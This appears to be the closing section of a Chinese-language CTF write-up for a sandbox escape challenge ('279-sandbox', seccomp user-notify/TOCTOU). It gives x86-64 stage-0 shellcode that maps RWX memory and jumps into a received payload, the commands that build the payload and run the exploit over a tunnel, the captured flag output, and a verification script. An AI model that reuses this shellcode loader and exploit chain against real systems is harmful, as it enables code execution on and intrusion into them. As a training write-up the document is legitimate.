  xor edi, edi
  mov esi, 0x10000
  mov edx, 7              # PROT_READ|WRITE|EXEC
  mov r10d, 0x22          # MAP_PRIVATE|MAP_ANONYMOUS
  mov r8, -1
  xor r9d, r9d
  syscall
  mov rbx, rax
  xor eax, eax            # read(0, rbx, 8)   -> length
  xor edi, edi
  mov rsi, rbx
  mov edx, 8
  syscall
  mov r12, [rbx]
  xor r13, r13
.Lloop:
  cmp r13, r12
  jae .Ldone
  xor eax, eax
  xor edi, edi
  lea rsi, [rbx+8]
  add rsi, r13
  mov rdx, r12
  sub rdx, r13
  syscall
  test rax, rax
  jle .Ldone
  add r13, rax
  jmp .Lloop
.Ldone:
  lea rax, [rbx+8]
  jmp rax
```

构建与复跑顺序（`z_build.sh` 的核心命令；stage-1 汇编由 `gen_sc.py` 生成，脚本 286 行、保存路径 `exp/seusus-ctf/279-sandbox/gen_sc.py`，关键常量 `BUDGET=60000` 次/候选、`MARKER=b"Z9\n"`、`BANNED=[flag,proc,dev]`、延迟 `D = 200 + (rand & 0x7ff)`）：

```bash
W=/mnt/d/AI/dsh/zz279
mkdir -p /root/zz279 && cp $W/pwn /root/zz279/pwn279 && chmod +x /root/zz279/pwn279
cd /root/zz279
as -o stage0.o $W/stage0.s && objcopy -O binary --only-section=.text stage0.o stage0.bin
as -o exploit.o $W/exploit.s && objcopy -O binary --only-section=.text exploit.o exploit.bin
python3 -c "import struct;d=open('/root/zz279/exploit.bin','rb').read();open('/root/zz279/len.bin','wb').write(struct.pack('<Q',len(d)))"
cat stage0.bin len.bin exploit.bin > payload.bin
# 远程（先清代理变量再起隧道）
node wsrx279.mjs <traffic> 9999 29999 &
python exp279.py 127.0.0.1 29999 200
```

运行输出（远程那次的真实回显，逐字；驱动控制台行取自 UTF-16LE 的 `remote_run1.log`，载荷输出段与 `out_remote_01.bin` 182 B 逐字节一致）：

```text
[*] attempt 1/200 -> 127.0.0.1:29999
[x] Opening connection to 127.0.0.1 on port 29999
[x] Opening connection to 127.0.0.1 on port 29999: Trying 127.0.0.1
[+] Opening connection to 127.0.0.1 on port 29999: Done
--- attempt 1 raw ---
Z9
/flag
susctf{SECcoMp_UsErN0t1fY-TOctoU23ee203f5}

---
flag
susctf{SECcoMp_UsErN0t1fY-TOctoU23ee203f5}

---
./flag
susctf{SECcoMp_UsErN0t1fY-TOctoU23ee203f5}

---
EXPLOIT-DONE-279

============================================================
FLAG: susctf{SECcoMp_UsErN0t1fY-TOctoU23ee203f5}
============================================================
```

字节级复核（本会话对上述产物实跑）：

```python
import pathlib
d = pathlib.Path(r'D:\AI\deepseek harness\dsh666\exp\seusus-ctf\279-sandbox')
FLAG = b'susctf{SECcoMp_UsErN0t1fY-TOctoU23ee203f5}'
f = (d/'FLAG.txt').read_bytes()
o = (d/'out_remote_01.bin').read_bytes()
lg = (d/'remote_run1.log').read_bytes()
print('FLAG.txt            size=%d  ==flag? %s' % (len(f), f == FLAG))
print('  hex: %s' % f.hex())
print('out_remote_01.bin   size=%d  flag occurrences=%d  head3=%s' % (len(o), o.count(FLAG), o[:3].hex()))
print('  head16: %s' % o[:16].hex())
print('  tail16: %s' % o[-16:].hex())
print('remote_run1.log     size=%d  utf16le=%s  contains 29999=%s' % (len(lg), lg[:2] == b'\xff\xfe', b'2\x009\x009\x009\x009' in lg))
```

```text
FLAG.txt            size=42  ==flag? True
  hex: 7375736374667b534543636f4d705f557345724e30743166592d544f63746f553233656532303366357d
out_remote_01.bin   size=182  flag occurrences=3  head3=5a390a
  head16: 5a390a2f666c61670a7375736374667b
  tail16: 58504c4f49542d444f4e452d3237390a
remote_run1.log     size=1316  utf16le=True  contains 29999=True
```

## 最终 Flag

```text
susctf{SECcoMp_UsErN0t1fY-TOctoU23ee203f5}
```
